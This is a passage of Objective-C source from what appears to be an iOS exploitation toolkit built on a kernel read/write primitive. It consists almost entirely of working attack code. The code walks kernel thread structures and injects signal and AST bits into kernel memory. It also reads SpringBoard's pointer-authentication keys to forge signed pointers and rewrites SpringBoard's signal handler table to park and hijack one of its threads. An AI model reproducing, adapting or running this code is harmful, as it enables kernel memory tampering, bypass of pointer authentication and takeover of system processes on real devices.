    if (!RCResolvePortKobject(selfTask, deliveryMach, &deliveryThread,
                              &operationError)) goto cleanup;

    uint64_t siglistAddress = deliveryThread + siglistCombinedOffset;
    uint64_t siglistWordAddress = siglistAddress & ~UINT64_C(7);
    uint64_t astWordAddress = deliveryThread + (o->thread_ast & ~7U);
    uint64_t originalSiglistWord = 0, originalASTWord = 0;
    if (!RCRead64(siglistWordAddress, &originalSiglistWord,
                  &operationError, @"delivery uu_siglist qword") ||
        !RCRead64(astWordAddress, &originalASTWord,
                  &operationError, @"delivery AST qword")) goto cleanup;
    unsigned sigShift = (siglistAddress & 7U) * 8U;
    uint64_t pendingBit = (uint64_t)signalBit << sigShift;
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    uint64_t astBit = (uint64_t)RCASTBSD << astShift;
    if ((originalSiglistWord & pendingBit) != 0 ||
        (originalASTWord & astBit) != 0) {
        operationError = RCError(131,
            @"delivery helper already carried SIGUSR1 or AST_BSD");
        goto cleanup;
    }
    uint64_t injectedSiglistWord = originalSiglistWord | pendingBit;
    uint64_t injectedASTWord = originalASTWord | astBit;
    if (!RCWrite64(siglistWordAddress, injectedSiglistWord,
                   &operationError, @"delivery pending SIGUSR1") ||
        !RCRead64(astWordAddress, &originalASTWord,
                  &operationError, @"delivery AST retarget")) goto cleanup;
    injectedASTWord = originalASTWord | astBit;
    if (!RCWrite64(astWordAddress, injectedASTWord,
                   &operationError, @"delivery AST_BSD")) goto cleanup;

    kern_return_t kr = thread_suspend(deliveryMach);
    if (kr == KERN_SUCCESS) kr = thread_resume(deliveryMach);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(kr,
            @"delivery helper context-switch nudge failed");
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 300; ++tick) {
        if (atomic_load_explicit(&gRCDuoSignalInjectionCount,
                                 memory_order_acquire) != 0) break;
        usleep(10000);
    }
    unsigned delivered = atomic_load_explicit(
        &gRCDuoSignalInjectionCount, memory_order_acquire);
    uint64_t finalSiglistWord = 0, finalASTWord = 0;
    BOOL finalRead = RCRead64(siglistWordAddress, &finalSiglistWord,
                              &operationError,
                              @"delivery final uu_siglist") &&
        RCRead64(astWordAddress, &finalASTWord, &operationError,
                 @"delivery final AST");
    if (!finalRead || delivered != 1 ||
        (finalSiglistWord & pendingBit) != 0) {
        if (!operationError) operationError = RCError(132,
            [NSString stringWithFormat:
                @"direct signal delivery failed count=%u pending=0x%016llx ast=0x%016llx",
                delivered, finalSiglistWord, finalASTWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_INJECT pass=1 thread_to_siglist=0x%x thread=0x%016llx delivered=%u pending_final=0x%016llx ast_final=0x%016llx",
        siglistCombinedOffset, deliveryThread, delivered,
        finalSiglistWord, finalASTWord);
    passed = YES;

cleanup:
    if (deliveryCreated) {
        atomic_store_explicit(&delivery.phase, 2, memory_order_release);
        if (deliveryPthread) pthread_join(deliveryPthread, NULL);
    }
    if (MACH_PORT_VALID(deliveryMach))
        mach_port_deallocate(mach_task_self(), deliveryMach);
    if (discoveryCreated) {
        atomic_store_explicit(&discovery.phase, 2, memory_order_release);
        if (discoveryPthread) pthread_join(discoveryPthread, NULL);
    }
    if (MACH_PORT_VALID(discoveryMach))
        mach_port_deallocate(mach_task_self(), discoveryMach);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                [NSString stringWithFormat:
                    @"signal injection bulk cleanup failed: %@",
                    krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    if (actionInstalled) (void)sigaction(SIGUSR1, &oldAction, NULL);
    if (!passed && error) *error = operationError ?: RCError(133,
        @"signal injection probe failed");
    return passed;
}
#endif

BOOL krw_duo_signal_injection_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(129,
            @"signal offset probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCProcUthreadList = 0x90,
        RCThreadZoneElementSize = 0x7e8,
        RCUthreadSnapshotMaximum = 0x300,
    };
    const uint32_t signalBit = UINT32_C(1) << (SIGUSR1 - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    struct sigaction oldAction = {0};
    BOOL actionInstalled = NO, sessionOpen = NO, helperCreated = NO;
    BOOL passed = NO;
    pthread_t helperPthread = NULL;
    RCDuoSignalInjectionContext helper = {0};
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, helperThread = 0;
    uint64_t firstThread = 0, firstUthread = 0, helperUthread = 0;
    uint8_t firstSnapshot[RCUthreadSnapshotMaximum] = {0};
    uint8_t before[RCUthreadSnapshotMaximum] = {0};
    uint8_t pending[RCUthreadSnapshotMaximum] = {0};

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalInjectionHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(SIGUSR1, &action, &oldAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal offset sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    actionInstalled = YES;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal offset bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;

    helper.blockSignal = YES;
    int createResult = pthread_create(&helperPthread, NULL,
        RCDuoSignalInjectionThread, &helper);
    if (createResult != 0 || !helperPthread) {
        operationError = RCError(createResult,
            @"signal offset helper pthread_create failed");
        goto cleanup;
    }
    helperCreated = YES;
    if (!RCWaitSignalInjectionThread(&helper, &operationError,
                                     @"signal offset helper")) goto cleanup;
    helperMach = atomic_load_explicit(&helper.threadPort,
                                      memory_order_acquire);
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread,
                              &operationError) ||
        !RCReadPointer(selfTask + o->task_threads, &firstThread,
                       &operationError, @"self first thread") ||
        !RCReadPointer(selfProc + RCProcUthreadList, &firstUthread,
                       &operationError, @"self first uthread")) goto cleanup;

    uint64_t firstThreadVA = firstThread & RCVAMask();
    uint64_t firstUthreadVA = firstUthread & RCVAMask();
    if (firstUthreadVA <= firstThreadVA) {
        operationError = RCError(134,
            @"uthread list did not follow the task's first thread");
        goto cleanup;
    }
    uint64_t threadSize64 = firstUthreadVA - firstThreadVA;
    if ((threadSize64 & 7) != 0 || threadSize64 < 0x508 ||
        threadSize64 > 0x600 ||
        threadSize64 >= RCThreadZoneElementSize) {
        operationError = RCError(135, [NSString stringWithFormat:
            @"implausible exact thread size 0x%llx", threadSize64]);
        goto cleanup;
    }
    uint32_t threadSize = (uint32_t)threadSize64;
    uint32_t uthreadSize = RCThreadZoneElementSize - threadSize;
    if (uthreadSize < 0x180 ||
        uthreadSize > sizeof(firstSnapshot)) {
        operationError = RCError(136, [NSString stringWithFormat:
            @"implausible exact uthread size 0x%x", uthreadSize]);
        goto cleanup;
    }
    if (!RCReadSignalProbeSnapshot(firstUthread, firstSnapshot, uthreadSize,
                                   &operationError,
                                   @"first tagged uthread")) goto cleanup;

    uint64_t listHeadVA = (selfProc + RCProcUthreadList) & RCVAMask();
    uint32_t listOffset = UINT32_MAX;
    unsigned listCandidates = 0;
    for (uint32_t offset = 8; offset + 8 <= uthreadSize; offset += 8) {
        uint64_t raw = 0;
        memcpy(&raw, firstSnapshot + offset, sizeof(raw));
        if ((raw & RCVAMask()) == listHeadVA) {
            listOffset = offset - 8;
            ++listCandidates;
        }
    }
    if (listCandidates != 1) {
        operationError = RCError(137, [NSString stringWithFormat:
            @"uthread list linkage found %u exact candidates",
            listCandidates]);
        goto cleanup;
    }

    uint64_t helperThreadVA = helperThread & RCVAMask();
    uint64_t currentUthread = firstUthread;
    unsigned traversed = 0;
    for (; traversed < 128 && currentUthread; ++traversed) {
        uint64_t currentVA = currentUthread & RCVAMask();
        if (currentVA == helperThreadVA + threadSize) {
            helperUthread = currentUthread;
            break;
        }
        uint64_t rawNext = 0;
        if (!RCRead64(currentUthread + listOffset, &rawNext,
                      &operationError, @"uthread list next")) goto cleanup;
        if (!rawNext) break;
        currentUthread = RCPointerForAccess(rawNext);
        if (!RCIsKernelPointer(currentUthread)) {
            operationError = RCError(138,
                @"uthread list contained an invalid tagged pointer");
            goto cleanup;
        }
    }
    if (!helperUthread) {
        operationError = RCError(139,
            @"signal helper was absent from the proc uthread list");
        goto cleanup;
    }

    if (!RCReadSignalProbeSnapshot(helperUthread, before, uthreadSize,
                                   &operationError,
                                   @"helper tagged uthread before")) {
        goto cleanup;
    }
    int killResult = pthread_kill(helperPthread, SIGUSR1);
    if (killResult != 0) {
        operationError = RCError(killResult,
            @"blocked pthread_kill offset discovery failed");
        goto cleanup;
    }
    usleep(50000);
    if (!RCReadSignalProbeSnapshot(helperUthread, pending, uthreadSize,
                                   &operationError,
                                   @"helper tagged uthread pending")) {
        goto cleanup;
    }
    uint32_t siglistOffset = UINT32_MAX;
    unsigned siglistCandidates = 0;
    for (uint32_t offset = 0; offset + 4 <= uthreadSize; offset += 4) {
        uint32_t oldValue = 0, newValue = 0;
        memcpy(&oldValue, before + offset, sizeof(oldValue));
        memcpy(&newValue, pending + offset, sizeof(newValue));
        if ((oldValue & signalBit) == 0 &&
            newValue == (oldValue | signalBit)) {
            siglistOffset = offset;
            ++siglistCandidates;
        }
    }
    if (siglistCandidates != 1) {
        operationError = RCError(140, [NSString stringWithFormat:
            @"uu_siglist discovery found %u exact candidates",
            siglistCandidates]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_OFFSETS pass=1 zone=0x%x thread=0x%x uthread=0x%x list=0x%x siglist=0x%x combined=0x%x traversed=%u",
        RCThreadZoneElementSize, threadSize, uthreadSize, listOffset,
        siglistOffset, threadSize + siglistOffset, traversed + 1);
    passed = YES;

cleanup:
    if (helperCreated) {
        atomic_store_explicit(&helper.phase, 2, memory_order_release);
        if (helperPthread) pthread_join(helperPthread, NULL);
    }
    if (MACH_PORT_VALID(helperMach))
        mach_port_deallocate(mach_task_self(), helperMach);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                [NSString stringWithFormat:
                    @"signal offset bulk cleanup failed: %@",
                    krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    if (actionInstalled) (void)sigaction(SIGUSR1, &oldAction, NULL);
    if (!passed && error) *error = operationError ?: RCError(141,
        @"signal offset discovery failed");
    return passed;
}

BOOL krw_duo_signal_park_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(142,
            @"signal park probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalActionCount = 32,
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 7,
    };
    const int kickSignal = SIGUSR1;
    const int parkSignal = SIGUSR2;
    const uint32_t kickBit = UINT32_C(1) << (kickSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = kickBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO;
    BOOL armed = NO, parked = NO, released = NO, passed = NO;
    struct sigaction oldLocalAction = {0};
    RCDuoPACSigner signer;
    RCInitializePACSigner(&signer);
    BOOL signerPrepared = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t pausePC = 0, getpidPC = 0, trampoline = 0;
    uint64_t signedPause = 0, signedGetpid = 0;
    uint64_t baselineState = 0, parkedState = 0;
    RCDuoSavedStateHead baselineHead = {0}, liveHead = {0};
    RCDuoSavedStateTail baselineTail = {0}, liveTail = {0};
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal park bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal park target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal park target was not SpringBoard");
        goto cleanup;
    }
    if (!RCReadPointer(targetTask + o->task_threads, &targetThread,
                       &operationError, @"signal park first thread") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal park target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal park target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(143,
            @"signal park target keys were invalid");
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(kickSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal park local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    uint64_t storedTrampoline = 0;
    if (!RCRead64(selfSigacts + RCSignalTrampolineOffset +
                      kickSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal park local trampoline")) goto cleanup;
    trampoline = storedTrampoline & kDuoUserVAMask;
    if (!trampoline) {
        operationError = RCError(144,
            @"signal park local trampoline was zero");
        goto cleanup;
    }
    if (sigaction(kickSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal park local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    pausePC = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    getpidPC = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!pausePC || !getpidPC) {
        operationError = RCError(145,
            @"signal park could not resolve pause/getpid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError)) goto cleanup;
    signerPrepared = YES;
    if (!RCExecutePACSigner(&signer,
                            pausePC, 0, getpidPC, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&signer);
    signerPrepared = NO;

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + kickSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalTrampolineOffset +
        kickSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalCatchMaskOffset +
        kickSignal * sizeof(uint32_t);
    fieldAddress[5] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[6] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal park field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] ||
        originalField[2] || originalField[3] ||
        (originalField[5] & signalBits) != 0 ||
        ((uint32_t)originalField[6] & signalBits) != 0) {
        operationError = RCError(146,
            @"SpringBoard SIGUSR1/SIGUSR2 state was not unused");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = signedPause;
    armedField[2] = trampoline;
    armedField[3] = trampoline;
    armedField[4] = 0;
    armedField[5] = originalField[5] &
        ~((uint64_t)signalBits << 32);
    armedField[6] = originalField[6] | signalBits;

    if (!RCReadSavedStateSparse(targetThread, &baselineState,
                                &baselineHead, &baselineTail,
                                &operationError,
                                @"signal park baseline state")) {
        goto cleanup;
    }
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal park arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    armed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_PARK armed=1 pid=%d thread=0x%016llx park_signal=%d kick_signal=%d pause=0x%016llx getpid=0x%016llx trampoline=0x%016llx baseline_pc=0x%016llx",
        targetPID, targetThread, parkSignal, kickSignal, pausePC, getpidPC,
        trampoline, baselineTail.pc);

    unsigned changedLogs = 0;
    for (unsigned tick = 0; tick < 600; ++tick) {
        NSError *sampleError = nil;
        uint64_t sampleState = 0;
        RCDuoSavedStateHead sampleHead = {0};
        RCDuoSavedStateTail sampleTail = {0};
        if (RCReadSavedStateSparse(targetThread, &sampleState,
                                   &sampleHead, &sampleTail,
                                   &sampleError,
                                   @"signal park wait state")) {
            if (sampleTail.pc >= pausePC &&
                sampleTail.pc < pausePC + 0x100) {
                parked = YES;
                parkedState = sampleState;
                liveHead = sampleHead;
                liveTail = sampleTail;
                break;
            }
            if (sampleTail.pc != baselineTail.pc && changedLogs < 8) {
                RCLog(logger,
                    @"RC DUO SIGNAL_PARK candidate_pc=0x%016llx baseline=0x%016llx tick=%u",
                    sampleTail.pc, baselineTail.pc, tick);
                ++changedLogs;
            }
        }
        usleep(100000);
    }
    if (!parked) {
        operationError = RCError(147,
            @"SpringBoard did not enter the pause handler in 60 seconds");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_PARK parked=1 thread=0x%016llx state=0x%016llx pc=0x%016llx sp=0x%016llx lr=0x%016llx x0=0x%016llx",
        targetThread, parkedState, liveTail.pc, liveTail.sp, liveTail.lr,
        liveHead.x0);

    unsigned outsideSamples = 0;
    for (unsigned tick = 0; tick < 1800; ++tick) {
        NSError *sampleError = nil;
        uint64_t sampleState = 0;
        RCDuoSavedStateHead sampleHead = {0};
        RCDuoSavedStateTail sampleTail = {0};
        if (RCReadSavedStateSparse(targetThread, &sampleState,
                                   &sampleHead, &sampleTail,
                                   &sampleError,
                                   @"signal park release state")) {
            BOOL stillParked = sampleTail.pc >= pausePC &&
                sampleTail.pc < pausePC + 0x100;
            outsideSamples = stillParked ? 0 : outsideSamples + 1;
            if (outsideSamples >= 3) {
                released = YES;
                liveTail = sampleTail;
                break;
            }
        }
        usleep(100000);
    }
    if (!released) {
        operationError = RCError(148,
            @"SpringBoard pause handler was not kicked in 180 seconds");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_PARK released=1 thread=0x%016llx pc=0x%016llx",
        targetThread, liveTail.pc);

cleanup:
    if (signerPrepared) RCDestroyPACSigner(&signer);
    if (localActionInstalled)
        (void)sigaction(kickSignal, &oldLocalAction, NULL);
    if (writtenFields && (!parked || released)) {
        BOOL restored = YES;
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            NSError *restoreError = nil;
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index],
                                       &restoreError,
                                       [NSString stringWithFormat:
                                           @"signal park restore field %d",
                                           index])) {
                restored = NO;
                if (!operationError) operationError = restoreError;
            }
        }
        if (restored) {
            writtenFields = 0;
            armed = NO;
            RCLog(logger,
                @"RC DUO SIGNAL_PARK restored=1 fields=%d",
                RCSignalFieldCount);
        }
    }
    if (parked && !released) {
        RCLog(logger,
            @"RC DUO SIGNAL_PARK stranded=1 actions_retained=1 send_SIGUSR1_to_pid_then_rerun_cleanup=1");
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus, [NSString stringWithFormat:
                @"signal park bulk cleanup failed: %@",
                krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    passed = parked && released && writtenFields == 0 && !operationError;
    if (passed) RCLog(logger,
        @"RC DUO SIGNAL_PARK result=PASS pid=%d parked=1 released=1 restored=1",
        targetPID);
    if (!passed && error) *error = operationError ?: RCError(149,
        @"signal park probe failed");
    return passed;
}

BOOL krw_duo_signal_address_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(150,
            @"signal address probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCodeBytes = 128,
    };
    const int callSignal = SIGUSR2;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo krwInfo = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO, passed = NO;
    NSMutableString *codeHex = nil;
    struct sigaction oldLocalAction = {0};
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t storedHandler = 0, storedTrampoline = 0;
    uint32_t selfSigreturnValidation = UINT32_MAX;
    uint32_t targetSigreturnValidation = UINT32_MAX;
    uint32_t selfSlide = 0, targetSlide = 0;
    intptr_t trampolineSlide = 0, getpidSlide = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal address bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    RCDuoProcBSDInfo identity = {0};
    int identityError = 0;
    BOOL identityRead = RCReadProcessIdentity(targetPID, &identity,
                                              &identityError);
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS pid=%d procinfo=%d errno=%d status=%u flags=0x%x start=%llu.%06llu name=%@ live_springboard=%d",
        targetPID, identityRead, identityError, identity.status,
        identity.flags, identity.startSeconds, identity.startMicroseconds,
        RCProcessIdentityName(&identity),
        identityRead && RCProcessIdentityIsLiveSpringBoard(&identity, NULL));
    if (identityRead &&
        !RCProcessIdentityIsLiveSpringBoard(&identity, NULL)) {
        operationError = RCError(159,
            @"target PID was not a live SpringBoard identity");
        goto cleanup;
    }

    if (!RCResolveProcByPID(getpid(), krwInfo.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(callSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal address local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    if (!RCRead64(selfSigacts + callSignal * sizeof(uint64_t),
                  &storedHandler, &operationError,
                  @"signal address local handler") ||
        !RCRead64(selfSigacts + RCSignalTrampolineOffset +
                      callSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal address local trampoline") ||
        !RCRead32(selfSigacts + 0x298, &selfSigreturnValidation,
                  &operationError,
                  @"signal address local sigreturn validation")) {
        goto cleanup;
    }
    if (sigaction(callSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal address local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    uint64_t trampoline = storedTrampoline & kDuoUserVAMask;
    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    if (!trampoline || storedHandler != RCLocalPACIA(canonicalHandler, 0)) {
        operationError = RCError(153,
            @"signal address PACIA0 or trampoline validation failed");
        goto cleanup;
    }
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    RCLogAddressMetadata(logger, @"stored_trampoline",
                         (const void *)(uintptr_t)trampoline);
    RCLogAddressMetadata(logger, @"getpid", getpidSymbol);

    static const char *const candidates[] = {
        "__sigtramp", "_sigtramp", "sigtramp", "__sigtramp2",
        "_sigtramp2", "__sigaction", "__sigaction_nobind",
        "__platform_sigaction",
    };
    for (unsigned index = 0;
         index < sizeof(candidates) / sizeof(candidates[0]); ++index) {
        void *candidate = dlsym(RTLD_DEFAULT, candidates[index]);
        if (candidate) {
            RCLogAddressMetadata(logger,
                [NSString stringWithFormat:@"dlsym(%s)", candidates[index]],
                candidate);
        }
    }
    uint8_t code[RCSignalCodeBytes] = {0};
    memcpy(code, (const void *)(uintptr_t)trampoline, sizeof(code));
    codeHex = [NSMutableString string];
    for (unsigned index = 0; index < sizeof(code); ++index) {
        [codeHex appendFormat:@"%02x", code[index]];
    }
    RCLog(logger, @"RC DUO SIGNAL_ADDRESS trampoline_bytes=%@", codeHex);

    if (!RCDyldSlideForAddress((const void *)(uintptr_t)trampoline,
                               &trampolineSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        trampolineSlide < 0 || getpidSlide < 0 ||
        (uint64_t)trampolineSlide > UINT32_MAX ||
        (uint64_t)getpidSlide > UINT32_MAX ||
        !RCResolveProcByPID(targetPID, krwInfo.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal address target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal address target was not SpringBoard");
        goto cleanup;
    }
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCRead32(selfTask + o->task_shared_region_slide, &selfSlide,
                  &operationError, @"signal address self slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"signal address target slide") ||
        !RCRead32(targetProc + o->proc_sigacts + 0x298,
                  &targetSigreturnValidation, &operationError,
                  @"signal address target sigreturn validation")) {
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    uint64_t firstRopKey = 0, firstJopKey = 0;
    unsigned keyThreads = 0, keyMismatches = 0;
    if (RCReadPointer(listHead, &currentThread, NULL,
                      @"signal address first target thread")) {
        for (unsigned index = 0; index < 32; ++index) {
            uint64_t ropKey = 0, jopKey = 0, nextThread = 0;
            if (!RCRead64(currentThread + o->thread_rop_pid, &ropKey, NULL,
                          @"signal address thread ROP key") ||
                !RCRead64(currentThread + o->thread_jop_pid, &jopKey, NULL,
                          @"signal address thread JOP key")) {
                break;
            }
            if (keyThreads == 0) {
                firstRopKey = ropKey;
                firstJopKey = jopKey;
            } else if (ropKey != firstRopKey || jopKey != firstJopKey) {
                ++keyMismatches;
            }
            ++keyThreads;
            if (!RCReadPointer(currentThread + o->thread_task_threads,
                               &nextThread, NULL,
                               @"signal address next target thread") ||
                nextThread == listHead) {
                break;
            }
            if (nextThread == currentThread) {
                ++keyMismatches;
                break;
            }
            currentThread = nextThread;
        }
    }
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS sigreturn_validation self=%u target=%u thread_keys_sampled=%u key_mismatches=%u",
        selfSigreturnValidation, targetSigreturnValidation, keyThreads,
        keyMismatches);
    unsigned existingActions = 0;
    for (int signalNumber = 1; signalNumber < 32; ++signalNumber) {
        uint64_t signedAction = 0, targetActionTrampoline = 0;
        if (!RCRead64(targetProc + o->proc_sigacts +
                          signalNumber * sizeof(uint64_t),
                      &signedAction, NULL,
                      @"signal address existing action") ||
            !RCRead64(targetProc + o->proc_sigacts +
                          RCSignalTrampolineOffset +
                          signalNumber * sizeof(uint64_t),
                      &targetActionTrampoline, NULL,
                      @"signal address existing trampoline")) {
            continue;
        }
        uint64_t canonicalAction = signedAction & kDuoUserVAMask;
        if (canonicalAction <= 1) continue;
        uint64_t localEquivalent = canonicalAction - targetSlide + selfSlide;
        Dl_info actionInfo = {0};
        BOOL described = dladdr((const void *)(uintptr_t)localEquivalent,
                                &actionInfo) != 0;
        RCLog(logger,
            @"RC DUO SIGNAL_ADDRESS existing_signal=%d handler=0x%016llx trampoline=0x%016llx local_image=%s local_symbol=%s",
            signalNumber, canonicalAction,
            targetActionTrampoline & kDuoUserVAMask,
            described && actionInfo.dli_fname ? actionInfo.dli_fname : "none",
            described && actionInfo.dli_sname ? actionInfo.dli_sname : "none");
        ++existingActions;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS existing_actions=%u", existingActions);
    uint64_t targetTrampoline = trampoline - (uint64_t)trampolineSlide +
